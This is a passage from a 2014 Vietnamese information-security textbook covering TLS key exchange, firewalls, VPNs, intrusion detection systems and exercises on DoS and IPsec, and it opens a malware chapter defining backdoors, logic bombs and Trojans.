(Change CipherSpec protocol) có thể thực hiện độc lập về sau này bất kỳ khi nào hai bên muốn để thiết lập lại các lựa chọn và thông số đặc tả mật mã. Điều này được khuyến khích làm để đảm bảo an toàn khi phiên làm việc đã thực hiện lâu (nhất là khi số thứ tự đã đạn ngưỡng tối đa cho phép).
Một phần quan trọng nằm lồng trong thủ tục bắt tay là nhiệm vụ trao đổi thông tin để xác lập khóa đối xứng (key exchange). Việc này thực hiện thông qua các thông điệp tùy chọn nói trên (tô xám trong hình vẽ). Có nhiệm phương án được cung cấp để tùy chọn:
- Sử dụng thuật toán RSA: khóa cần thiết lập được mã hóa bởi khóa công khai RSA
- Sử dụng thuật toán Diffie-Hellman, phương án lâu dài (Fixed Diffie-
Hellman): các tham số công khai được cung cấp bằng chứng chỉ
- Sử dụng thuật toán Diffie-Hellman, phương án ngắn hạn (Ephemeral Diffie-
Hellman): các giá trị mật là ngắn hạn, các thông điệp ký bởi RSA hoặc DSS
- Sử dụng Diffie-Hellman, phương án ẩn danh (Anonymous Diffie-Hellman):
không xác thực các khóa công khai; phương án này có thể bị tấn công bằng kiểu kẻ-ngồi-giữa (the man-in-the-middle)
8.5 PHÕNG VỆ CHO HỆ THỐNG KẾT NỐI MẠNG
Một hệ thống kết nối mạng, là một hệ thống có khả năng bị bộc lộ ra môi trường bên ngoài, có tiềm năng bị tấn công thông qua giao diện của nó với môi trường ngoài
(mà phổ biến là Internet). Trước đây, các hệ thống thông tin của các tổ chức và doanh nghiệp lớn thường đóng kín do nhu cầu của việc bảo vệ các thông tin và dữ liệu quan trọng, nhạy cảm. Tuy nhiên sự phát triển lớn mạnh của Internet cùng với tính xã hội hóa cao của nó, hầu hết các hệ thống thông tin này đã phải ít nhiều mở ra kết nối với
Internet, để có thể cung cấp dịch vụ và tự quảng cáo cho nó đến cộng đồng người sử dụng rất lớn trên Internet. Vì vậy đối với các chủ nhân của các hệ thống mở này, vấn đề đảm báo an toàn chống lại tấn công và khai thác trái phép thông qua Internet trở nên một vấn đề hết sức quan trọng, cấp bách. Các giải pháp về xác thực và điều khiển truy nhập mà ta nghiên cứu qua các chương trước đây chính là một trong những công cụ trọng yếu giúp bảo vệ các hệ thống này. Các giải pháp xác thực giúp xác minh đúng


## Trang 173
<a id="p173"></a>

Cơ sở An toàn Thông tin – 2014
172 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội đối tượng người truy nhập hệ thống từ xa thông qua Internet trong khi điều khiển truy nhập sẽ cho chỉ cho phép người sử dụng khai thác hệ thống đúng theo phạm vi thẩm quyền của mình. Tuy nhiên vẫn còn rất nhiều vấn đề an toàn khác nằm ngoài giới hạn giải quyết của các giải pháp nói trên, trong đó có những vấn đề rất lớn như chống tấn công từ chối dịch vụ, hiện nay vẫn chưa có những giải pháp thực sự triệt để.
Trong khuôn khổ của một giáo trình cơ sở cho an toàn thông tin, chúng tôi không thể giới thiệu kỹ và rộng về một địa hạt lớn như thế này (an ninh mạng). Tiếp sau đây chúng tôi sẽ chỉ cung cấp thêm cho người đọc một số khái niệm cơ bản về vài giải pháp công cụ phổ biến nhất: bức tưởng lửa, mạng riêng ảo và hệ dò tìm đột nhập.
8.5.1 Bức tưởng lửa
Bức tường lửa (firewall, FW) là một hệ thống thiết bị và/hoặc phần mềm có chức năng chặn và “lọc” giao thông dữ liệu giữa hệ thống bên trong (cái cần phải bảo vệ) và môi trường bên ngoài (không đáng tin cậy). Thông thường, FW là một chương trình cài đặt trên một thiết bị chuyên dụng, bố trí như một cổng vào ra duy nhất cho liên lại giữa phía bên trong hệ thống cần bảo vệ và phía bên ngoài.
Mục đích chung của FW là nhằm giữ những “điều xấu” không thể lan vào bên trong hệ thống cần bảo vệ, vì vậy, các FW được cài đặt các chính sách an toàn thiết kế cụ thể để phòng tránh những “điều xấu” cụ thể có thể xảy ra này. Ví dụ như, có thể thiết kế chính sách để chỉ cho hệ thống phép liên lạc với (chấp nhận các packet đi tới/từ) một số địa chỉ hoặc người sử dụng trong một danh sách chỉ định, trong diện một số hoạt động cho phép (như các ứng dụng cụ thể nào đó). Về việc thiết kế và cài đặt các chính sách, có thể xảy ra tranh cãi, không thống nhất trong cộng đồng sử dụng (các
NSD, nhà phát triển và chuyên gia an ninh). Cụ thể là có 2 xu hướng rõ rệt trong việc đề ra kiểu chiến lược ngầm định: “Cái gì không bị nêu rõ ràng là cấm thì có nghĩa là được phép” hoặc “Cái gì không nêu rõ ràng là được phép thì có nghĩa là bị cấm”. Giới
NSD thường ưa thích kiểu ngầm định thứ nhất, trong khi giới quan trị và chuyên gia an ninh lại muốn áp dụng kiểu ngầm định thứ hai.
Có thể coi FW là một bộ máy giám sát (reference monitor), thường được cài đặt ở vị trí có thể điểu khiển, giám sát luồng giao thông vào/ra hệ thống. Nó cũng thường được cài đặt như một máy tính độc lập để khó bị tấn công đột nhập, đồng thời cũng được thiết kế gọn, tối giản để tiện lợi cho công tác phân tích và quản trị, bảo trì. Do tầm quan trọng như là cầu kết nối duy nhất này, hiệu năng xử lý cao (tốc độ) là điều rất quan trọng, đòi hỏi FW phải được tối ưu hóa về mặt chức năng, loại bỏ các chức năng phụ không thực sự liên quan đến nhiệm vụ chính. Thông thưởng mã chương trình FW được tối ưu hóa trên một hệ điều hành thu gọn, tối giản cho mục đích chính. Bên cạnh mục đích tăng cường hiệu năng, sự bố trí tối ưu cũng giúp cho việc phòng chống kẻ tấn công tiêm mã độc và chính chương trình của FW.
Sau đây ta sẽ điểm qua một số loại FW cơ bản và nguyên tắc hoạt động của chúng. Để tiện cho người đọc tra cứu tài liệu nước ngoài, chúng tôi để nguyên tên gọi tiếng Anh.


## Trang 174
<a id="p174"></a>

Cơ sở An toàn Thông tin – 2014
173 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình 8.11: Minh họa cài đặt một PFG cho một mạng LAN
Packet Filtering Gateway (PFG). Đây là FW loại đơn giản nhất nhưng cũng rất hiệu quả nếu dùng phù hợp: nó chỉ đơn giản là kiểm soát (lọc hay cho phép đi qua) các gói tin chỉ dựa vào thông tin ở header của chúng, cụ thể là địa chỉ IP nguồn và đích, địa chỉ TCP port nguồn và đích. Tất nhiên PFG không quan tâm đến nội dung bên trong của gói tin, tức là bản chất của dịch vụ mà gói tin này thuộc về. Hình 8.11 cho ta ví dụ minh họa trong đó, mạng LAN được bảo vệ bởi một PFG mà sẽ cho phép liên lạc tới một mạng bên ngoài trong khi chỉ định cấm liên lạc tới một mạng khác. Vì nguyên tắc kiểm soát khá đơn giản này, loại FW này có thể bị qua mặt bởi kẻ tấn công có thể tạo các gói tin với địa chỉ giả mạo, chính là loại mà nó cho phép đi qua.
Statefull Firewall (SF). Đây là loại FW “thông minh” hơn một chút, nó phần nào để ý đến trạng thái (state) của gói tin, tức là vai trò của gói tin trong một hoạt động của giao thức nào đó hay dịch vụ, tức là có thể theo dõi một chuỗi các gói tin trên một luồng, và qua đó phát hiện được những tấn công tinh vi hơn mà PFG đã bỏ qua.
Application Proxy (AP). Còn được gọi là bastion host, là một loại FW phát triển phức tạp, có thể đóng vai trò đại diện, thay mặt một máy chủ ứng dụng (application server) để giao tiếp với các ứng dụng khách hàng (application client) bên môi trường ngoài. Thông qua việc kiểm soát các yêu cầu và hoạt động mà máy khách hàng tương tác với AP (máy khách hàng vẫn không biết mà “tưởng” là tương tác với máy chủ ứng dụng), quản trị hệ thống có thể cho phép những yêu cầu an toàn được chuyển tiếp tới máy chủ ứng dụng, hoặc loại bỏ những yêu cầu vượt quá phạm vi cho phép. Phần nào đó hoạt động kiểm soát của AP tương tự như hình thức hoạt động của kẻ tấn công trong kiểu tấn công kẻ-ngồi-giữa (the-man-in-the-middle attack).
8.5.2 Mạng riêng ảo
Với sự phát triển toàn cầu hóa nhanh chóng, thực tế cho thấy có rất nhiều công ty có nhiều chi nhánh, văn phòng hoặc nhà máy, nằm rải rác ở nhiều vùng, thành phố


![is-textbook trang 174](../assets/is-textbook/p0174.webp)


## Trang 175
<a id="p175"></a>

Cơ sở An toàn Thông tin – 2014
174 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội khác nhau, thậm chí là trên nhiều nước, nhiều châu lục khác nhau (các tập đoàn đa quốc gia). Trước đây, khi chưa phổ biến các mạng công cộng xuyên châu lục như mạng
Internet, các công ty này này phải tốn tiền để cài đặt kênh thuê bao riêng của các công ty điện thoại và truyền thông khác, để có thể kết nối liên lạc giữa mỗi cặp chi nhánh.
Các mạng kết nối như vậy được gọi là các mạng riêng (private networks). Cho đến ngày nay vấn tồn tại những mạng như vậy, dù rằng sự ra đời của Internet và hạ tầng truyền thống hiện đại đã đem lại các giải pháp mới, kinh tế hơn rất nhiều. Đương nhiên, các mạng riêng có thể đảm bảo tính an toàn rất cao, vì kẻ đột nhập tấn công bắt buộc phải thực hiện tấn công vào hạ tầng vật lý (thay vì các tầng cao hơn, dễ dàng hơn); tuy nhiên, thuê bao riêng với giải thông cao là rất đắt tiền. Giải pháp hiện đại thay thế cho các mạng sử dụng thuê bao riêng hiện nay là xây dựng các mạng riêng ảo, dịch từ virtual private networks – VPN, tức ra tạo ra một mạng con, kết nối logic giữa các điểm cần thiết trên nền của các mạng công cộng (chẳng hạn sử dụng các dịch vụ của các nhà cung cấp ATM hay Internet). Tất nhiên là người ta mong muốn thiết kế làm sao để tạo được sự an toàn cao, chống xâm nhập bên ngoài, để đảm bảo tính riêng biệt của mạng con này.
Ban đầu các VPN được xây dựng thông qua khai thác các mạng truyền thông cáp quang theo tiêu chuẩn ATM, nhưng xu thế chung hiện nay đang là xây dựng VPN trực tiếp trên Internet, thông qua những kết nối “đưởng hầm” (tunnel) giữa các nút.
Một thiết kế phổ biến là xây dựng cho mỗi nút mạng VPN (ứng với mỗi văn phòng hay chi nhánh của công ty) một bức tưởng lửa (FW) và xây dựng một “đưởng hầm” giữa hai FW của 2 nút. “Đưởng hầm” này có thể đảm bảo bằng việc sử dụng IPSec, tức là một SA (security association) sẽ được thiết kế cho mỗi cặp nút, để đảm bảo một kênh truyền bảo mật, xác thực và ngăn cản mọi quan sát, phân tích nhìn từ bên ngoài, tức là không kém mấy so với việc sử dụng thuê bao riêng.
Hình 8.12: (a) Mạng riêng sử dụng thuê bao riêng; (b) VPN trên Internet
Hình 8.12 đưa ra minh họa về mạng riêng dùng thuê bao và VPN trên Internet sử dụng firewall và đường hầm kết nối. Mỗi firewall sẽ vừa tạo ra sự cách biệt cho mỗi nút với mỗi mô trường ngoài, vừa cung cấp cơ chế kết nối đường hầm trên cơ sở sử dụng IPSEC (thông thường các gói bảo mật này đã hỗ trợ sẵn trong phần mềm FW).
Các nút thông qua FW sẽ bắt tay với nhau để thương lượng tham số bảo mật và thiết


![is-textbook trang 175](../assets/is-textbook/p0175.webp)


## Trang 176
<a id="p176"></a>

Cơ sở An toàn Thông tin – 2014
175 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội lập các SA, qua đó giao thực đóng gói bảo mật ESP sẽ được sử dụng trong chế độ đường hầm. Tóm lại ta có thể tạo nên một VPN qua sự kết hợp khá tự nhiên của việc dùng các FW, IPsec dùng với ESP trong chế độ đường hầm; cơ chế này tạo ra một vỏ bọc cách biệt mạng riêng ảo này với thế giới bên ngoài. Cơ chế này cũng có ưu điểm là tạo ra sự trong suốt, vô hình đối với các trình ứng dụng; chỉ các FW phải quan tâm và quản lý các SA. Chỉ duy nhất người quản trị phải biết đến và quan tâm đến cơ chế này thông qua việc quản lý và cấu hình các FW
8.5.3 Hệ thống dò tìm đột nhập
Hầu hết các cơ chế an toàn mà chúng ta đã đề cập trước đây, như xác thực người dùng hay bức tường lửa, nhằm phòng chống ngăn cản những kẻ tấn công từ bên ngoài.
Tuy nhiên có một tỷ lệ rất cao các cuộc tấn công phá hoại được ghi nhận là từ bên trong, có thể là do những NSD có dã tâm hoặc do kẻ tấn công bên ngoài đã đột nhập thành công qua những bức tường bảo vệ nói trên. Việc dò tìm và phát hiện những tấn công loại này được thực hiện bởi các hệ thống có tên gọi là hệ dò tìm đột nhập, dịch từ
Intrusion Detection Systems – IDS. Các hệ IDS thường được cài đặt như một thiết bị độc lập, phổ biến nhất là một máy tính với phần mềm chuyên dụng, nhằm tiến hành giám sát để phát hiện các hoạt động đáng nghi ngờ, có khả năng gây nguy hiểm đang diễn ra trong hệ thống cần bảo vệ. Sự hoạt động của một hệ thống có phần tương tự như một máy cảm biến phát hiện sự cố cháy ở các tòa nhà. Cơ chế hoạt động cơ bản của nó được minh họa qua hình 8.13.
Hình vẽ 8.13: Các bộ phận cơ bản của một hệ IDS
Các chức năng chính của một hệ IDS như sau:


![is-textbook trang 176](../assets/is-textbook/p0176.webp)


## Trang 177
<a id="p177"></a>

Cơ sở An toàn Thông tin – 2014
176 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- Theo dõi giám sát các hoạt động của NSD và của hệ thống
- Kiểm soát thanh tra (auditing) cấu hình hệ thống để phát hiện các lỗi cấu hình hay các điểm nhạy cảm (vulnerabilities)
- Đánh giá tính toàn vẹn của phần lõi chủ chốt của hệ thống và các tệp dữ liệu
- Nhận dạng các mẫu tấn công đã biết qua theo dõi các hoạt động hệ thống
- Phát hiện và định danh các hoạt động bất thường thông qua các phân tích thông kê
- Sửa các lỗi cấu hình sai
- Cài đặt và vận hành bẫy hoạt động để tóm bắt thông tin về kẻ xâm nhập
Có một số loại IDS cơ bản như sau. Hệ dò tìm dựa trên đặc tính dấu vết
(Signature-based IDS) hoạt động dựa trên việc phân tích phát hiện các tấn công đột nhập đã có lịch sử hoạt động trước đây (có thể ở nơi khác) mà cách thức và cơ chế hoạt động của chúng đã được ghi nhận và phân tích để tóm được dấu hiệu đặc trưng
(signature). Tất nhiên các hệ IDS loại này chỉ phát hiện được các tấn công mà sự tồn tại là đã biết và phân tích về chúng là đủ nhiều để có thể ghi nhận được dấu hiệu đặc trưng. Các dấu hiệu đặc trưng này thường được chắt lọc dựa trên những phân tích thông kê. Tất nhiên người ta cố gắng để tìm ra những dấu hiệu đặc trưng mang tính khái quát cao, có thể phát hiện được cả các tấn công ngay kể cả khi nó đã có nhưng biến dị ít nhiều khác đi so với nguyên gốc.
Để thoát khỏi việc dò tìm chỉ dựa trên sự so khớp với những dấu hiệu đã biết của các tấn công đã tồn tại, hệ dò tìm dựa trên tri thức kinh nghiệm (heuristic IDS) để ý đến những dấu hiệu hoạt động bất thường, bao gồm những hành vi lạ, rất không điển hình của người dùng. Thông thường với những tấn công đột nhập tinh vi, mỗi hành vi cụ thể của nó thường tỏ ra hợp lệ, không phải là một dấu hiệu đáng nghi đã biết nào, nhưng sau một chuỗi các sự chuyển dịch tinh vi của những hành vi có vẻ như hợp lệ, hệ thống có thể rơi vào trạng thái bị thao túng bởi kẻ đột nhập. Vì vậy, để có thể phát hiện sự bất thường thông qua việc có thể xâu chuỗi các hành động liên tục để phân tích, người ta đưa ra một công cụ gọi lại máy suy diễn (inference engine). Những máy suy diễn này có thể hoạt động theo một trong hai nguyên lý cơ bản, dựa-trạng thái (state-based) hay dựa-mô hình (model-based). Chúng ta sẽ không đi sâu vào bản chất của chúng ở đây, nhưng có thể hiệu chung là cả hai nguyên lý này đều nhằm đến việc phát hiện ra được dấu hiệu của chuỗi hành vi đáng nghi, mà nó có thể dẫn hệ thống đến một trạng thái thiếu an toàn.
Mỗi hệ IDS là một thiết bị mạng, hay một phần mềm chạy trên một máy tính nối mạng, do vậy đều có thể bị tấn công và có thể bị vô hiệu hóa (chẳng hạn như bởi một tấn công DoS bố trí riêng biệt) làm mất chức năng bảo vệ hệ thống lớn. Tình huống rất có thể là, một kẻ tấn công khi đã có bước đột nhập thành công đầu tiên sẽ ngay lập tức tìm cách “khóa miệng” luôn hệ IDS bảo vệ cho hệ thống lớn. Biện pháp thường xuyên


## Trang 178
<a id="p178"></a>

Cơ sở An toàn Thông tin – 2014
177 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội được dùng để tránh khỏi các tình huống trên là cài đặt các IDS trong chế độ ẩn, tàng hình (stealth mode). Cụ thể là một hệ IDS sẽ có hai giao diện (interface) kết nối mạng với hệ thống lớn, trong đó một để theo dõi và giám sát hoạt động hệ thống lớn và một là để có thể thông qua nó mà chủ động đưa ra báo động hoặc tín hiệu cảnh báo đến hệ thống lớn. Vì hoạt động theo nguyên lý “bị động”, tức là chỉ cho luồng gói tin đi qua và ghi nhận chứ không hề tự phát đi, giao diện mạng thứ nhất có thể được bố trí như tàng hình: địa chỉ của nó không hề được công bố ở đâu, đến các router bên trong hệ thống cũng không được tiết lộ. Khi cần chủ động đưa ra cảnh báo, hệ IDS sẽ sử dụng giao diện thứ hai, nằm hoàn toàn tách biệt trên một mạng khác.
Có một số hệ IDS đặc biệt được thiết kế với những nguyên lý riêng biệt. Phần mềm tripwire (1998) được biết tới như một công cụ phát hiện việc can thiệp sửa chữa mã chương trình trái phép. Ban đầu khi khởi động, nó tính toán giá trị băm của hàng loạt các tệp và dữ liệu hệ thống quan trọng rồi lưu trữ các giá trị băm này tại một nơi tách biệt an toàn. Sau này, khi cần kiểm tra xem hệ thống có bị xâm nhập và sửa đổi trái phép, các giá trị băm này có thể được tính lại và so sánh với các giá trị gốc đã lưu trữ, từ đó có thể phát hiện ra các nghi vấn tấn công. Một số hệ IDS cũng được thiết kế như các máy quét, ví dụ như ISS Scanner hay Nessus, có thể dùng để kiểm tra và phát hiện các nghi vấn và lỗ hổng an toàn. Cuối cùng, các giếng mật (honeypot) cũng được coi như là các IDS, mà ở đó người ta thiết lập một môi trường giả lập với điều kiện dễ dàng và hấp dẫn để lôi kéo các tấn công đột nhập, qua đó bí mật quan sát và thu thập thông tin hành vi của các kẻ đột nhập này.


## Trang 179
<a id="p179"></a>

Cơ sở An toàn Thông tin – 2014
178 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
CÂU HỎI VÀ BÀI TẬP
1. Tấn công DOS có phải chỉ xảy ra duy nhất với giao thức TCP? Nếu có các khả năng xảy ra ở nơi khác, hãy phân tích.
2. Tại sao nói thiết kế giao thức TCP còn “ngây thơ” với quan niệm an toàn thông tin hiên đại? Tại sao việc sửa chữa “sự ngây thơ” nay là không dễ?
3. TCB là gì? Vai trò của nó trong tấn công DDoS lên giao thức TCP.
4. Cho biết sự khác biệt của DDoS và DoS. Cơ chế thực hiện của DDoS có liên quan thế nào với mã độc. Có thể phòng chống để ngăn cản trước khi DDoS xảy ra được không?
5. Phân tích để thấy được sự khó khăn (chưa có giải pháp triệt để) trong vấn đề dò tìm phát hiện kẻ tấn công DDoS, đặc biệt là khi kẻ địch dùng hình thức tấn công phản xạ (Reflective DDoS).
6. Nêu và phân tích giải pháp phòng chống tấn công Ingress Filtering. Tại sao nói việc thực hiện giải pháp này không có tính khả thi cao?
7. Giải thích từ viết tắt AIMD và cho biết tấn công mạng liên quan tới nó.
8. Một hệ thống máy chủ tên gọi BCS đã được tăng cường năng lực chống tấn công DoS nên có thể đáp ứng tối đa 30 nghìn TCB mở đồng thời. Kẻ tấn công
DoS theo kiểu dòng thác TCP-SYN sẽ phải đảm bảo tốc độ phát tin thế nào để hệ máy chủ trên bắt đầu rơi vào trạng thái từ chối dịch vụ (ngưỡng timeout cho một TCB là 511 giây)?
9. Một hệ thống máy chủ tên gọi BCS đã được tăng cường năng lực chống tấn công DoS nên có thể đáp ứng tối đa 215 yêu cầu mở kênh ở trạng thái chờ. Sâu mã độc tên gọi Wormy được một tin tặc phát triển sao cho nó có thể “lẻn” vào một máy chủ nào đó, chiếm dụng điều khiển bán phần để lén gửi một luồng gói tin tấn công với tốc độ 8Mb/s tới một máy nạn nhân nào đó. Hãy tính xem, sử dụng Wormy tin tặc này sẽ phải tuyển mộ bao nhiêu máy tay sai để có thể thực hiện một tấn công DDoS thành công đối với hệ thống BCS (giả thiết
RTT= 200ms, máy chủ sẽ đóng TCB cũ nhất khi có yêu cầu mới mà hết quota mở TCB)?
10. Phân tích vai trò của các giao thức thành phần trong gói IPsec. Ý nghĩa của khái niệm SA?
11. Phân tích sự khác biệt của 2 chế độ vận hành trong bảo mật IPsec.
12. Nêu 2 lựa chọn dịch vụ của giao thức ESP. Ý nghĩa của việc tạo ra nhiều lựa chọn này?
13. Cơ chế chống tấn công phát lại dùng trong giao thức AH?
14. Có mấy phần điều khiển (header) có mặt trong một gói tin của giao thức ESP dùng ở chế độ đường hầm. Nếu ý nghĩa của chúng và vẽ sơ đồ minh họa.


## Trang 180
<a id="p180"></a>

Cơ sở An toàn Thông tin – 2014
179 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
15. Mô tả sơ đồ ngăn xếp của bộ giao thức TLS. Các thông số sử dụng trong giao thức con TLS Record được thiết lập khi nào, ở đâu?
16. Giao thức bắt tay của TLS chia thành mấy pha? Có các tùy chọn hay không và ý nghĩa của chúng?
17. Phân biệt khái niệm session và connection trong TLS. Có khái niệm tương tự connection trong IPsec hay không?
18. Liên hệ khái niệm connection và tên cũ SSL của TLS.
19. Phân tích và so sánh chung giữa IPsec và TLS .
20. Ý nghĩa của khái niệm Master Secret trong TLS
21. Cho đoạn văn tiếng Anh sau đây: “A personal firewall is an application program that runs on a workstation to block unwanted traffic, usually from the network. A personal firewall can complement the work of a conventional firewall by screening the kind of data a single host will accept, or it can compensate for the lack of a regular firewall, as in a private DSL or cable modem connection. The personal firewall is configured to enforce some policy. Combining a virus scanner with a personal firewall is both effective and efficient.” Căn cứ vào đoạn văn này hãy đưa ra một giải pháp sử dụng FW cá nhân kết hợp với một phần mềm quét virus để lọc bỏ các virus trong email.
22. Hãy phân tích ý nghĩa của cách cài đặt FW trong sơ đồ hình vẽ 8.14
Hình vẽ 8.14: Cài đặt FW trong mạng riêng
23. Hãy tra cứu thêm các tài liệu trên mạng để tìm hiểu đầy đủ về các loại FW có nói trong bảng so sánh sau đây; trên cơ sở đó, giải thích rõ về các nội dung so sánh được đưa ra.
Packet
Filtering
Stateful
Inspection
Application
Proxy
Guard Personal
Firewall
Simplest More complex Even more
complex
Most complex Similar to packet
filtering firewall
Sees only
addresses and
service protocol
type
Can see either
addresses or data
Sees full data
portion of
packet
Sees full text of
communication
Can see full data
portion of packet


![is-textbook trang 180](../assets/is-textbook/p0180.webp)


## Trang 181
<a id="p181"></a>

Cơ sở An toàn Thông tin – 2014
180 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Packet
Filtering
Stateful
Inspection
Application
Proxy
Guard Personal
Firewall
Auditing
difficult
Auditing possible Can audit
activity
Can audit activity Canand usually
doesaudit
activity
Screens based
on connection
rules
Screens based on
information
across packetsin
either header or
data field
Screens based
on behavior of
proxies
Screens based on
interpretation of
message content
Typically,
screens based on
information in a
single packet,
using header or
data
Complex
addressing rules
can make
configuration
tricky
Usually
preconfigured to
detect certain
attack signatures
Simple proxies
can substitute
for complex
addressing
rules
Complex guard
functionality can
limit assurance
Usually starts in
"deny all
inbound" mode,
to which user
adds trusted
addresses as they
appear
24. Thay vì dùng IPsec, ta có thể dùng công cụ TLS để thiết lập các VPN được không? Hay phân tích cụ thể.
25. Khảo sát thêm các tài liệu về IDS (nguồn Internet), từ đó hãy mô tả, phân tích và so sánh hai khái niệm “false nagatives” và “false positives”. Các IDS cần thiết kế với những tiêu chí gì, có liên quan đến 2 yếu tố nói trên?


**Bảng (nhận dạng tự động):**

| Packet | Stateful | Application | Guard | Personal |
|---|---|---|---|---|
| Filtering | Inspection | Proxy |  | Firewall |
| Auditing difficult | Auditing possible | Can audit activity | Can audit activity | Canand usually doesaudit activity |
| Screens based on connection | Screens based on information | Screens based on behavior of | Screens based on interpretation of | Typically, screens based on |
| rules | across packetsin either header or | proxies | message content | information in a single packet, |
|  | data field |  |  | using header or data |
| Complex | Usually | Simple proxies | Complex guard | Usually starts in |
| addressing rules can make | preconfigured to detect certain | can substitute for complex | functionality can limit assurance | "deny all inbound" mode, |
| configuration tricky | attack signatures | addressing rules |  | to which user adds trusted addresses as they |
|  |  |  |  | appear |


## Trang 182
<a id="p182"></a>

Cơ sở An toàn Thông tin – 2014
181 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Chương IX
MÃ ĐỘC VÀ AN TOÀN PHẦN MỀM
Chương này sẽ trình bày và nêu tóm tắt một số chủ đề phổ biến xung quanh việc phòng ngừa các dạng mã độc và cơ chế hoạt động của chúng. Các dạng mã độc cơ bản đều lan truyền phổ biến qua mạng Internet dưới hình thức truyền thống như virus, backdoor cửa sau (cửa sau), hay hiện đại hơn như sâu (worm) và các dạng mã độc tấn công lỗ hổng ứng dụng Web. Trong khuôn khổ của một giáo trình cơ sở, tác giả sẽ chỉ giới thiệu và phân tích cơ chế hoạt động và lây lan của các mã độc và không đi vào trình bày các phương pháp phòng chống và ngăn chặn (phù hợp cho các sách tham khảo chuyên sâu hơn). Tuy nhiên chúng tôi sẽ chú ý phân tích các cơ chế hoạt động điển hình của mã độc, dựa trên khai thác lỗi phần mềm phổ biến (chẳng hạn như lỗi tràn bộ đệm). Chương này cũng sẽ trình bày một số vấn đề phổ biến liên quan đến an toàn thông tin trong xây dựng trang Web và ứng dụng Web, tập trung chủ yếu vào hai loại nguy cơ tấn công nguy hiểm nhất là Cross-Site Scripting và SQL injection.
Các chủ đề được trình bày là:
- Khái niệm mã độc
- Virus máy tính
- Sâu máy tính (Worm)
- Lỗi phần mềm tràn-bộ-đệm và cơ chế khai thác
- Tổng quan về an toàn ứng dụng Web
- Đọc thêm: Giới thiệu về tấn công liên trang (Cross-Site Scripting, XSS)
- Đọc thêm: Giới thiệu về tấn công tiêm mã lệnh SSL (SSL injection)
9.1 KHÁI NIỆM MÃ ĐỘC
Phần lớn các phần mềm được tạo ra với mục đích giúp ích cho con người, tuy nhiên cũng có một số phần mềm được tạo ra với động cơ xấu, gây hại cho người sử dụng. Các phần mềm này được gọi là phần mềm độc hại. Phần mềm độc hại được chia làm hai loại cơ bản: loại tồn tại ký sinh trong chương trình chủ và loại tồn tại độc lập.
Các phần mềm tồn tại ký sinh trong phần mềm chủ không phải là một chương trình hoàn chỉnh mà chỉ là một đoạn mã, không có khả năng tự hoạt động, vì vậy nó thường được chèn vào một chương trình hoàn chỉnh nào đó (gọi là chương trình chủ). Các phần mềm độc hại thuộc loại này có thể kể đến virus máy tính, bom logic, backdoor,
Trojan.


## Trang 183
<a id="p183"></a>

Cơ sở An toàn Thông tin – 2014
182 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Loại thứ hai, các phần mềm độc hại tồn tại độc lập, là các chương trình hoàn chỉnh, có khả năng tồn tại độc lập và vì vậy có thể được lên lịch và chạy bởi hệ điều hành. Sâu máy tính (worm) và bot (tay sai gây ra tấn công DoS) là hai ví dụ điển hình của loại này.
9.1.1 Backdoor
Backdoor còn có một tên gọi khác là trapdoor, là một cổng bí mật để xâm nhập vào chương trình, giúp cho người nào biết nó thì có thể nhanh chóng xâm nhập vào chương trình mà không cần phải thực hiện đầy đủ các thủ tục về an toàn thông tin thông thường. Backdoor có thể là độc hại nhưng cũng có thể là hữu ích, tùy vào mục đích của người sử dụng nó. Từ trước đến nay, người ta vẫn sử dụng backdoor như một cách để sửa lỗi và kiểm thử các chương trình phần mềm, các backdoor như vậy được gọi là maintenance hook. Chằng hạn, khi phát triển một phần mềm mà chức năng đăng nhập (login) của nó đòi hỏi những thủ tục rất dài dòng và phức tạp, để đăng nhập được người dùng phải nhập rất nhiều thông tin và phải trải qua rất nhiều bước. Để tiết kiệm thời gian trong quá trình tìm lỗi và kiểm thử, lập trình viên thường chèn thêm vào chương trình một đoạn mã mà nó có thể nhận ra những ID đăng nhập đặc biệt, mà đối với ID này thì toàn bộ các thủ tục đăng nhập dài dòng được lược bỏ. Thông thường backdoor phải được loại bỏ khi chương trình đã được hoàn thiện và bàn giao cho bên sử dụng (khách hàng của công ty phần mềm). Tuy nhiên có nhiều trường hợp, chúng bị bỏ quên do vô tình hoặc cũng có thể được để lại với một ý đồ nào đó. Backdoor trở thành mối đe dọa khi những lập trình viên xấu sử dụng nó để xâm nhập vào chương trình một cách trái phép.
9.1.2 Bom logic
Bom logic là một trong những phần mềm độc hại cổ điển nhất, xuất hiện trước virus máy tính và sâu máy tính. Bom logic là một đoạn mã lệnh được chèn vào một chương trình chính thống (chương trình được tạo ra với mục đích hợp pháp) và nó được kích hoạt khi một điều kiện nào đó thỏa mãn. Điều kiện kích hoạt có thể là một ngày, tháng cụ thể, sự xuất hiện của một tập tin cụ thể hoặc việc chạy một chương trình cụ thể. Một khi được kích hoạt, bom logic sẽ thực hiện các hoạt động gây hại như thay đổi nội dung tệp tin, xóa toàn bộ các tệp tin, dừng toàn bộ hệ thống, …
9.1.3 Ngựa Trojan
Ngựa Trojan (thường được gọi tắt là trojan) là một chương trình hoặc một thủ tục câu lệnh bề ngoài có vẻ là hữu ích, vô hại nhưng bên trong lại chứa một đoạn mã thực hiện những chức năng gây hại. Kẻ tấn công thường tạo các chương trình ngựa
Trojan là các chương trình thu hút được người dùng như game, phần mềm tiện ích, …
Người dùng thiếu cảnh giác sau khi sử dụng các phần mềm ngựa Trojan thì đoạn mã độc bên trong ngựa Trojan sẽ được kích hoạt và thực hiện các hoạt động gây hại như thay đổi phân quyền của các file làm cho nó bị truy cập được bởi tất cả mọi người, thu


## Trang 184
<a id="p184"></a>

Cơ sở An toàn Thông tin – 2014
